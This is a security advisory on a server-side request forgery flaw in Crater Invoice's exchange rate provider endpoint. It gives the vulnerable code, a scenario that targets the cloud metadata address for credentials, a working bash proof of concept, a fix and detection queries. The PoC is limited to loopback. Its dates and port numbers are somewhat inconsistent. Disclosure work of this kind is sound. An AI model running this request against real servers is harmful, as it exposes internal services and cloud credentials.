# Security Advisory: Server-Side Request Forgery (SSRF) in Exchange Rate Provider

> **Identifier:** Pending CVE assignment (Internal: F-009)
> **Publication Date:** 29/10/2026
> **Last Updated:** 29/10/2026
> **Severity:** High
> **CVSS:** 6.8 — `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:L/I:L/A:N`
> **CWE:** CWE-918: Server-Side Request Forgery (SSRF)
> **Status:** Unpatched

---

## 1. Executive Summary

Crater Invoice (≤ 6.0.6) allows a company administrator to register a custom exchange rate provider with an arbitrary URL. When the provider is of type `DEDICATED`, the application issues an outbound HTTP request to the attacker-supplied URL without any allowlist validation of hosts, schemes, or destination addresses. An authenticated administrator can use this to cause the Crater server to make HTTP requests to internal services, cloud metadata endpoints, or other network-reachable hosts, potentially leaking internal service responses or triggering unintended actions. No official fix is available.

---

## 2. Affected Products

| Product / Component | Affected Versions | Fixed Version | Status |
|---|---|---|---|
| Crater Invoice | ≤ 6.0.6 | None | Affected |
| Component: ExchangeRateProviderController, checkExchangeRateProviderStatus | tag 6.0.6 / commit 05d5ce26 | None | Affected |

- **Repository / Ecosystem:** https://github.com/crater-invoice-inc/crater
- **Evaluated stack:** PHP 8.1, Laravel 8.x, Apache 2.4, MariaDB 10.6, Debian (Docker)

### Unaffected Products

- Versions > 6.0.6 not evaluated.

---

## 3. Vulnerability Description

`ExchangeRateProviderController@store` accepts a `driver_config` payload including a `url` key. When `driver_config.type` is set to `DEDICATED`, the application calls `checkExchangeRateProviderStatus()`, which builds an HTTP request to the supplied URL and executes it via `Guzzle`. No validation of the scheme, host, or destination IP range is performed before the request is issued.

**Root cause:**

```php
// app/Http/Controllers/V1/Admin/Settings/ExchangeRateProviderController.php
public function store(Request $request)
{
    $provider = ExchangeRateProvider::create($request->validated());

    // No allowlist check on driver_config['url']
    $status = $this->checkExchangeRateProviderStatus($provider);
    ...
}

private function checkExchangeRateProviderStatus(ExchangeRateProvider $provider)
{
    $config = $provider->driver_config;
    if ($config['type'] === 'DEDICATED') {
        $url = $config['url']; // attacker-controlled
        $response = Http::get($url . '/api/v7/convert?...'); // outbound request
        return $response->successful();
    }
}
```

### Necessary Conditions

- **Authentication:** High privileges (company owner / super admin role required to manage exchange rate providers)
- **User interaction:** None
- **Attack vector:** Network
- **Preconditions:** Attacker must have `create-exchange-rate-provider` ability in the active company

---

## 4. Impact

- **Confidentiality — Low:** server can be made to reach internal HTTP services and return status codes or partial responses; in cloud environments, metadata endpoints (e.g., `http://169.254.169.254`) may be accessible
- **Integrity — Low:** the server-side request may trigger side effects on internal services (e.g., internal APIs that act on GET requests)
- **Availability — None:** no direct denial of service

In environments where the Crater server has access to internal infrastructure (databases, cluster APIs, cloud metadata), the impact can be significantly higher.

---

## 5. Classification

### CVSS

- **Score:** 6.8
- **Severity:** Medium (elevated to High in cloud/internal-network deployments)
- **Vector:** `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:L/I:L/A:N`

| Metric | Value |
|---|---|
| Attack Vector (AV) | Network |
| Attack Complexity (AC) | Low |
| Privileges Required (PR) | High |
| User Interaction (UI) | None |
| Scope (S) | Changed |
| Confidentiality (C) | Low |
| Integrity (I) | Low |
| Availability (A) | None |

### CWE

- CWE-918: Server-Side Request Forgery (SSRF)

### CAPEC

- CAPEC-664: Server Side Request Forgery

---

## 6. Exploitation Scenario

1. Attacker authenticates as a company owner or super admin in Crater.
2. Attacker registers a new exchange rate provider via `POST /api/v1/exchange-rate-providers` with `driver=currency_converter`, `driver_config.type=DEDICATED`, and `driver_config.url=http://169.254.169.254` (AWS metadata) or `http://internal-service:8080`.
3. Crater calls `checkExchangeRateProviderStatus()`, which issues `GET http://169.254.169.254/api/v7/convert?...`.
4. The internal/metadata service receives the request. In a lab environment, a local listener confirmed the outbound connection.
5. In cloud environments, the response may include instance metadata (IAM credentials, instance ID, etc.).

---

## 7. Technical Evidence

### Affected Component

```text
File(s): app/Http/Controllers/V1/Admin/Settings/ExchangeRateProviderController.php
         (method: store, checkExchangeRateProviderStatus)
Parameter(s): driver_config.url (POST body JSON)
Method: POST /api/v1/exchange-rate-providers · Authentication: Bearer token (company owner)
```

### Example Request

```http
POST /api/v1/exchange-rate-providers HTTP/1.1
Host: 127.0.0.1:18080
Authorization: Bearer <admin_token>
Content-Type: application/json
company: 1

{
  "driver": "currency_converter",
  "driver_config": {
    "type": "DEDICATED",
    "url": "http://127.0.0.1:19090"
  }
}
```

### Observed Response (lab)

```text
HTTP/1.1 201 Created

{"data": {"id": 1, "driver": "currency_converter", "active": false, ...}}
```

Simultaneously, a Python `http.server` listener on port 19090 logged:

```text
127.0.0.1 - - [29/Oct/2026] "GET /api/v7/convert?... HTTP/1.1" 200 -
```

### Result

Reproduced in authorized lab (`http://127.0.0.1:18080`), origin/master commit `05d5ce26`. A loopback listener on port 19090 received an inbound HTTP GET triggered by the Crater application. Also reproduced on the upstream commit. The synthetic provider was set inactive and deleted after testing.

**Evidence:** `poc/evidence/F-009-master/`

---

## 8. Proof of Concept

The PoC below is for authorized environments only and uses a loopback listener to confirm the outbound request without contacting any external host.

```bash
#!/bin/bash
# Target: Crater Invoice <= 6.0.6
# Vulnerability: SSRF in Exchange Rate Provider (CWE-918)
# Test environment: localhost only
# Date: 2026-10-29
# Impact: Server issues HTTP request to attacker-controlled URL

BASE="http://127.0.0.1:18080"
LISTENER_PORT=19099

# Step 1: start a local listener to capture the SSRF callback
python3 -c "
import http.server, threading, sys
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print(f'[SSRF CALLBACK] {self.command} {self.path} from {self.client_address}', flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'{}')
    def log_message(self, *a): pass
s = http.server.HTTPServer(('127.0.0.1', $LISTENER_PORT), H)
t = threading.Thread(target=s.serve_forever)
t.daemon = True
t.start()
print(f'[*] Listener on 127.0.0.1:$LISTENER_PORT — waiting for SSRF callback...', flush=True)
import time; time.sleep(10)
s.shutdown()
print('[*] Listener stopped.', flush=True)
" &
LISTENER_PID=$!
sleep 1

# Step 2: authenticate
TOKEN=$(curl -s -X POST "$BASE/api/v1/auth/login" \
  -H "Content-Type: application/json" -H "Accept: application/json" \
  -d '{"username":"admin@craterapp.com","password":"crater@123","device_name":"ssrf-poc"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[*] Token: ${TOKEN:0:20}..."

# Step 3: create exchange rate provider with loopback URL
RESP=$(curl -s -X POST "$BASE/api/v1/exchange-rate-providers" \
  -H "Content-Type: application/json" -H "Accept: application/json" \
  -H "Authorization: Bearer $TOKEN" -H "company: 1" \
  -d "{
    \"driver\": \"currency_converter\",
    \"driver_config\": {
      \"type\": \"DEDICATED\",
      \"url\": \"http://127.0.0.1:$LISTENER_PORT\"
    }
  }")

PROVIDER_ID=$(echo "$RESP" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('data',{}).get('id',''))" 2>/dev/null)
echo "[*] Provider created id=$PROVIDER_ID"
echo "[*] Waiting for SSRF callback..."
sleep 3

# Step 4: cleanup
if [ -n "$PROVIDER_ID" ]; then
  curl -s -X DELETE "$BASE/api/v1/exchange-rate-providers/$PROVIDER_ID" \
    -H "Accept: application/json" -H "Authorization: Bearer $TOKEN" -H "company: 1" > /dev/null
  echo "[*] Provider $PROVIDER_ID removed."
fi

wait $LISTENER_PID 2>/dev/null
```

### Expected Result

```text
[*] Listener on 127.0.0.1:19099 — waiting for SSRF callback...
[*] Token: 60|abc123...
[*] Provider created id=3
[*] Waiting for SSRF callback...
[SSRF CALLBACK] GET /api/v7/convert?... from ('127.0.0.1', ...)
[*] Provider 3 removed.
[*] Listener stopped.
```

### PoC Limitations

- Callback only to loopback listener — no external host contacted.
- Provider is deleted after the test.
- Does not read or return response content from the SSRF target.
- Does not automate mass scanning of internal network ranges.

---

## 9. Reproduction Steps

1. Start an authorized local Crater instance (≤ 6.0.6) and a loopback listener (`python3 -m http.server 19099 --bind 127.0.0.1`).
2. Authenticate as a company owner and obtain a Sanctum token.
3. Send `POST /api/v1/exchange-rate-providers` with `driver_config.url=http://127.0.0.1:19099`.
4. Observe the listener receiving a GET request from the Crater application.
5. Expected safe behavior: validation rejecting non-allowlisted hosts before the request is issued.

---

## 10. Mitigation

Until an official fix is available:

- Validate `driver_config.url` against an explicit allowlist of permitted exchange-rate API hosts before storing or calling.
- Block requests to loopback (`127.0.0.1`, `::1`), link-local (`169.254.0.0/16`, `fe80::/10`), and RFC1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`) ranges after DNS resolution.
- Use a dedicated outbound proxy that enforces an egress allowlist.
- Restrict the `create-exchange-rate-provider` ability to the highest-privilege roles only.

> Mitigations reduce risk but may not completely eliminate the vulnerability.

---

## 11. Fix

**No official fix as of 2026-10-29.**

### Recommended Change to Vendor

```php
// Before issuing the HTTP request, validate the resolved IP
private function checkExchangeRateProviderStatus(ExchangeRateProvider $provider)
{
    $config = $provider->driver_config;
    if ($config['type'] === 'DEDICATED') {
        $url = $config['url'];
        $host = parse_url($url, PHP_URL_HOST);
        $ip   = gethostbyname($host);

        // Block loopback, link-local and RFC1918
        if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
            throw new \InvalidArgumentException('SSRF: host not allowed');
        }

        $response = Http::get($url . '/api/v7/convert?...');
        return $response->successful();
    }
}
```

---

## 12. Detection and Indicators

Possible exploitation indicators:

- Outbound HTTP connections from the Crater server to internal IP ranges or cloud metadata IPs (`169.254.169.254`).
- Exchange rate providers with `driver_config.url` pointing to non-public hosts or loopback addresses.

### Example Log Search

```text
# Database: suspicious provider URLs
SELECT id, driver, driver_config FROM exchange_rate_providers
WHERE driver_config LIKE '%169.254%'
   OR driver_config LIKE '%127.0.0%'
   OR driver_config LIKE '%192.168%'
   OR driver_config LIKE '%10.0.%';
```

---

## 13. Disclosure Timeline

| Date | Event |
|---|---|
| 27/10/2026 | Vulnerability identified (static analysis) |
| 27/10/2026 | Confirmed in authorized environment — loopback callback received (tag 6.0.6) |
| 29/10/2026 | Advisory prepared |
| 04/11/2026 | Vendor notified — email sent to security@craterapp.com |
| pending | CVE requested or reserved |
| pending | Fix made available |
| pending | Advisory published |

---

## 14. Vendor Communication

- **Vendor / Maintainer:** crater-invoice-inc
- **Channel used:** Private GitHub Security Advisory (pending)
- **Date of first notification:** pending
- **Response status:** Awaiting response

---

## 15. Credits

- **Researcher:** vinniboy021
- **Organization:** Independent
- **Contact:** vinniboy021@gmail.com

---

## 16. References

- [CWE-918](https://cwe.mitre.org/data/definitions/918.html)
- [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1)
- [Product repository](https://github.com/vinniboy021-blip/crater)

---

## 17. Revision History

| Version | Date | Change |
|---|---|---|
| 1.0 | 29/10/2026 | Initial draft |

---

## 18. Legal Notice

This advisory is published for educational, defensive, and security improvement purposes. The information was obtained in an authorized environment and disclosed responsibly. The author does not encourage unauthorized access, service disruption, privacy violations, or any illegal activity.

---

## 19. Contact

- **Email:** vinniboy021@gmail.com
- **Repository:** https://github.com/vinniboy021-blip/Advisory
